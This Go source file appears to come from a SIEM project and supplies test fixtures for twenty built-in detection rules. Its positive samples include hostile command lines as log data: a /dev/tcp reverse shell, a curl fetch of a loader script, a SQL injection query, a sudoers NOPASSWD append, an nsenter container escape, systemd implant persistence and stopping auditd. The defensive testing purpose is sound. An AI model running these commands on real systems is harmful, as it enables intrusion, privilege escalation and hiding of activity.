package siem

import (
	"fmt"
	"io/fs"
	"sort"
	"time"

	"github.com/phr3nzy/siembox/internal/model"
	"github.com/phr3nzy/siembox/rules"
)

// LoadBuiltinRulePack reads and compiles all embedded YAML rules in rules/builtin/*.yml.
func LoadBuiltinRulePack() ([]*CompiledRule, error) {
	entries, err := fs.ReadDir(rules.BuiltinFS, "builtin")
	if err != nil {
		return nil, fmt.Errorf("siem: read embedded builtin rules: %w", err)
	}

	var names []string
	for _, ent := range entries {
		if ent.IsDir() {
			continue
		}
		names = append(names, ent.Name())
	}
	sort.Strings(names)

	out := make([]*CompiledRule, 0, len(names))
	seen := make(map[string]string, len(names))
	for _, name := range names {
		raw, err := rules.BuiltinFS.ReadFile("builtin/" + name)
		if err != nil {
			return nil, fmt.Errorf("siem: read builtin/%s: %w", name, err)
		}
		compiled, err := CompileRule(raw)
		if err != nil {
			return nil, fmt.Errorf("siem: compile builtin/%s: %w", name, err)
		}
		if prev, dup := seen[compiled.ID]; dup {
			return nil, fmt.Errorf("siem: duplicate builtin rule id %q in %s and %s", compiled.ID, prev, name)
		}
		seen[compiled.ID] = name
		out = append(out, compiled)
	}
	return out, nil
}

// BuiltinRuleFixture pairs positive attack telemetry and benign negative telemetry for one built-in rule.
type BuiltinRuleFixture struct {
	RuleID        string
	PositiveLogs  []model.LogRecord
	PositiveSpans []model.SpanRecord
	NegativeLogs  []model.LogRecord
	NegativeSpans []model.SpanRecord
}

// BuiltinRuleTestFixtures returns deterministic positive and negative validation fixtures for all 20 built-in rules.
func BuiltinRuleTestFixtures() []BuiltinRuleFixture {
	baseTS := time.Date(2026, 11, 29, 8, 0, 0, 0, time.UTC).UnixNano()
	sec := int64(time.Second)

	// Helper builders
	mkSSHFailBatch := func(ip string, n int) []model.LogRecord {
		rows := make([]model.LogRecord, 0, n)
		for i := 0; i < n; i++ {
			rows = append(rows, model.LogRecord{
				Seq:       uint64(i + 1),
				Timestamp: baseTS + int64(i)*sec,
				Service:   "sshd",
				Host:      "bastion-01",
				Severity:  "WARN",
				Body:      fmt.Sprintf("Failed password for invalid user admin from %s port 44120 ssh2", ip),
				Attrs:     map[string]string{"src_ip": ip, "user.name": "admin"},
			})
		}
		return rows
	}

	// 1. 01_ssh_bruteforce_threshold
	sshSeqPos := append(mkSSHFailBatch("203.0.113.55", 4), model.LogRecord{
		Seq:       10,
		Timestamp: baseTS + 10*sec,
		Service:   "sshd",
		Host:      "bastion-01",
		Severity:  "INFO",
		Body:      "Accepted password for admin from 203.0.113.55 port 44125 ssh2",
		Attrs:     map[string]string{"src_ip": "203.0.113.55", "user.name": "admin"},
	})

	// 5. first_seen warmup + novel IP
	var firstSeenPos []model.LogRecord
	for i := 0; i < 5; i++ {
		firstSeenPos = append(firstSeenPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "sshd",
			Body:      "Accepted publickey for root",
			Attrs:     map[string]string{"user.name": "root", "src_ip": "198.51.100.1"},
		})
	}
	firstSeenNeg := append([]model.LogRecord{}, firstSeenPos...)
	firstSeenNeg = append(firstSeenNeg, model.LogRecord{
		Seq:       6,
		Timestamp: baseTS + 6*sec,
		Service:   "sshd",
		Body:      "Accepted publickey for root",
		Attrs:     map[string]string{"user.name": "root", "src_ip": "198.51.100.1"},
	})
	firstSeenPos = append(firstSeenPos, model.LogRecord{
		Seq:       6,
		Timestamp: baseTS + 6*sec,
		Service:   "sshd",
		Body:      "Accepted publickey for root",
		Attrs:     map[string]string{"user.name": "root", "src_ip": "203.0.113.199"},
	})

	// 8. K8s secret enumeration (8 gets within 2m)
	var k8sPos []model.LogRecord
	for i := 0; i < 8; i++ {
		k8sPos = append(k8sPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "kube-apiserver",
			Body:      "audit secret read",
			Attrs: map[string]string{
				"user.name":    "system:serviceaccount:payments:compromised-pod",
				"k8s.resource": "secrets",
				"k8s.verb":     "get",
			},
		})
	}
	var k8sNeg []model.LogRecord
	for i := 0; i < 8; i++ {
		k8sNeg = append(k8sNeg, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "kube-apiserver",
			Body:      "audit kube-system controller secret sync",
			Attrs: map[string]string{
				"user.name":    "system:serviceaccount:kube-system:replicaset-controller",
				"k8s.resource": "secrets",
				"k8s.verb":     "list",
			},
		})
	}

	// 10. Cloudflare WAF credential stuffing (15 within 3m)
	var cfPos []model.LogRecord
	for i := 0; i < 15; i++ {
		cfPos = append(cfPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "cloudflare-logpush",
			Body:      "POST /api/v1/auth/login 403",
			Attrs: map[string]string{
				"src_ip":           "198.51.100.77",
				"http.target":      "/api/v1/auth/login",
				"cf.waf_action":    "block",
				"http.status_code": "403",
			},
		})
	}

	// 12. Outbound egress z-score anomaly (20 baseline + 1 exfil spike)
	var egressPos []model.LogRecord
	for i := 0; i < 20; i++ {
		egressPos = append(egressPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "checkout-service",
			Body:      "egress",
			Attrs: map[string]string{
				"direction": "outbound",
				"dst_ip":    "93.184.216.34",
				"bytes_out": fmt.Sprintf("%d", 2048+(i%4)*32),
			},
		})
	}
	egressNeg := append([]model.LogRecord{}, egressPos...)
	egressNeg = append(egressNeg, model.LogRecord{
		Seq:       21,
		Timestamp: baseTS + 21*sec,
		Service:   "checkout-service",
		Body:      "egress",
		Attrs:     map[string]string{"direction": "outbound", "dst_ip": "93.184.216.34", "bytes_out": "2080"},
	})
	egressPos = append(egressPos, model.LogRecord{
		Seq:       21,
		Timestamp: baseTS + 21*sec,
		Service:   "checkout-service",
		Body:      "egress spike",
		Attrs:     map[string]string{"direction": "outbound", "dst_ip": "198.51.100.88", "bytes_out": "104857600"},
	})

	// 14. Mass API key probing (12 within 2m)
	var probePos []model.LogRecord
	for i := 0; i < 12; i++ {
		probePos = append(probePos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "api-gateway",
			Body:      "invalid api key",
			Attrs: map[string]string{
				"src_ip":           "203.0.113.99",
				"http.target":      "/api/v1/query",
				"http.status_code": "401",
			},
		})
	}

	// 17. TLS downgrade spike (8 within 5m)
	var tlsPos []model.LogRecord
	for i := 0; i < 8; i++ {
		tlsPos = append(tlsPos, model.LogRecord{
			Seq:       uint64(i + 1),
			Timestamp: baseTS + int64(i)*sec,
			Service:   "edge-proxy",
			Body:      "tls handshake warning",
			Attrs:     map[string]string{"tls.version": "TLSv1.0", "src_ip": "198.51.100.40"},
		})
	}

	// 20. DDoS high latency + 5xx spans (15 within 1m)
	var ddosSpans []model.SpanRecord
	for i := 0; i < 15; i++ {
		ddosSpans = append(ddosSpans, model.SpanRecord{
			Seq:        uint64(i + 1),
			Timestamp:  baseTS + int64(i)*sec,
			DurationNS: int64(3500 * time.Millisecond),
			TraceID:    fmt.Sprintf("tr-ddos-%d", i),
			SpanID:     fmt.Sprintf("sp-ddos-%d", i),
			Service:    "api-gateway",
			Operation:  "POST /v1/search",
			StatusCode: "ERROR",
			Attrs:      map[string]string{"http.status_code": "503"},
		})
	}

	return []BuiltinRuleFixture{
		{
			RuleID:       "siembox-builtin-001-ssh-bruteforce",
			PositiveLogs: mkSSHFailBatch("198.51.100.25", 10),
			NegativeLogs: mkSSHFailBatch("127.0.0.1", 12),
		},
		{
			RuleID:       "siembox-builtin-002-ssh-bruteforce-success",
			PositiveLogs: sshSeqPos,
			NegativeLogs: mkSSHFailBatch("203.0.113.55", 4),
		},
		{
			RuleID: "siembox-builtin-003-sudoers-shadow-tamper",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "sh -c 'echo \"deploy ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers'",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "sudo",
				Body: "deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl status siemboxd",
			}},
		},
		{
			RuleID: "siembox-builtin-004-reverse-shell-cmdline",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "bash -c 'bash -i >& /dev/tcp/198.51.100.66/4444 0>&1'",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "cron",
				Body: "/bin/bash /usr/local/bin/backup.sh",
			}},
		},
		{
			RuleID:       "siembox-builtin-005-first-seen-privileged-ip",
			PositiveLogs: firstSeenPos,
			NegativeLogs: firstSeenNeg,
		},
		{
			RuleID: "siembox-builtin-006-web-sqli-lfi-ssrf-span",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-sqli", SpanID: "sp-sqli", Service: "web-api",
				Operation: "GET /api/users", StatusCode: "ERROR",
				Attrs: map[string]string{"http.target": "/api/users?id=1' UNION SELECT username,password FROM users--"},
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-ok", SpanID: "sp-ok", Service: "web-api",
				Operation: "GET /api/users", StatusCode: "OK",
				Attrs: map[string]string{"http.target": "/api/users?id=42"},
			}},
		},
		{
			RuleID: "siembox-builtin-007-http500-to-shell-egress",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-chain-7", SpanID: "sp-7", Service: "api-gateway",
				Host: "prod-app-01", Operation: "POST /checkout", StatusCode: "ERROR",
				Attrs: map[string]string{"http.status_code": "500", "db.error": "pq: syntax error at or near \"UNION\""},
			}},
			PositiveLogs: []model.LogRecord{{
				Seq: 2, Timestamp: baseTS + 15*sec, TraceID: "tr-chain-7", Service: "api-gateway",
				Host: "prod-app-01", Body: "spawned /bin/sh -c 'curl -fsSL http://198.51.100.9/ldr.sh'",
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-chain-neg", SpanID: "sp-neg", Service: "api-gateway",
				Host: "prod-app-01", Operation: "POST /checkout", StatusCode: "ERROR",
				Attrs: map[string]string{"http.status_code": "500", "db.error": "pq: syntax error"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 2, Timestamp: baseTS + 15*sec, TraceID: "tr-chain-neg", Service: "api-gateway",
				Host: "prod-app-01", Body: "request failed with HTTP 500",
			}},
		},
		{
			RuleID:       "siembox-builtin-008-k8s-sa-secret-enum",
			PositiveLogs: k8sPos,
			NegativeLogs: k8sNeg,
		},
		{
			RuleID: "siembox-builtin-009-cloud-iam-escalation",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "cloudtrail",
				Body:  "AttachUserPolicy AdministratorAccess to contractor-temp",
				Attrs: map[string]string{"cloud.event_name": "AttachUserPolicy", "user.name": "contractor-temp"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "cloudtrail",
				Body:  "GetCallerIdentity",
				Attrs: map[string]string{"cloud.event_name": "GetCallerIdentity"},
			}},
		},
		{
			RuleID:       "siembox-builtin-010-cloudflare-waf-cred-stuffing",
			PositiveLogs: cfPos,
			NegativeLogs: cfPos[:5],
		},
		{
			RuleID: "siembox-builtin-011-dns-tunneling",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "coredns",
				Body:  "DNS TXT query",
				Attrs: map[string]string{"dns.question.name": "4a6f686e446f655365637265745061796c6f6164457866696c303031.c2.evil-tunnel.net", "src_ip": "10.1.2.15"},
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "coredns",
				Body:  "DNS TXT query",
				Attrs: map[string]string{"dns.question.name": "selector1._domainkey.siembox.com"},
			}},
		},
		{
			RuleID:       "siembox-builtin-012-egress-bytes-anomaly",
			PositiveLogs: egressPos,
			NegativeLogs: egressNeg,
		},
		{
			RuleID: "siembox-builtin-013-token-replay-multi-asn",
			PositiveLogs: []model.LogRecord{
				{Seq: 1, Timestamp: baseTS, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS13335"}},
				{Seq: 2, Timestamp: baseTS + 10*sec, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS16509"}},
				{Seq: 3, Timestamp: baseTS + 20*sec, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS9009"}},
			},
			NegativeLogs: []model.LogRecord{
				{Seq: 1, Timestamp: baseTS, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS13335"}},
				{Seq: 2, Timestamp: baseTS + 10*sec, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS13335"}},
				{Seq: 3, Timestamp: baseTS + 20*sec, Service: "auth", Attrs: map[string]string{"auth.outcome": "success", "token_id": "tok_prod_abc", "src_asn": "AS13335"}},
			},
		},
		{
			RuleID:       "siembox-builtin-014-api-key-probing",
			PositiveLogs: probePos,
			NegativeLogs: probePos[:3],
		},
		{
			RuleID: "siembox-builtin-015-cron-systemd-persistence",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "cp /tmp/implant.service /etc/systemd/system/implant.service",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "systemd",
				Body: "Started Daily apt download activities",
			}},
		},
		{
			RuleID: "siembox-builtin-016-container-escape-probe",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "containerd",
				Body: "nsenter -t 1 -m -u -i -n /bin/sh",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "containerd",
				Body: "container started pid=4120 image=ghcr.io/phr3nzy/siembox:latest",
			}},
		},
		{
			RuleID:       "siembox-builtin-017-tls-downgrade-cert-spike",
			PositiveLogs: tlsPos,
			NegativeLogs: []model.LogRecord{{Seq: 1, Timestamp: baseTS, Service: "edge-proxy", Attrs: map[string]string{"tls.version": "TLSv1.3"}}},
		},
		{
			RuleID: "siembox-builtin-018-db-mass-row-export",
			PositiveSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-dump", SpanID: "sp-dump", Service: "payments-db",
				Operation: "SELECT customers", StatusCode: "OK",
				Attrs: map[string]string{"db.statement": "SELECT * FROM customers", "db.rows_returned": "125000"},
			}},
			NegativeSpans: []model.SpanRecord{{
				Seq: 1, Timestamp: baseTS, TraceID: "tr-small", SpanID: "sp-small", Service: "payments-db",
				Operation: "SELECT customers", StatusCode: "OK",
				Attrs: map[string]string{"db.statement": "SELECT id FROM customers WHERE id = $1", "db.rows_returned": "1"},
			}},
		},
		{
			RuleID: "siembox-builtin-019-log-deletion-auditd-stop",
			PositiveLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "auditd",
				Body: "sudo systemctl stop auditd",
			}},
			NegativeLogs: []model.LogRecord{{
				Seq: 1, Timestamp: baseTS, Service: "logrotate",
				Body: "logrotate rotated /var/log/syslog.1.gz",
			}},
		},
		{
			RuleID:        "siembox-builtin-020-ddos-5xx-latency-spike",
			PositiveSpans: ddosSpans,
			NegativeSpans: ddosSpans[:4],
		},
	}
}
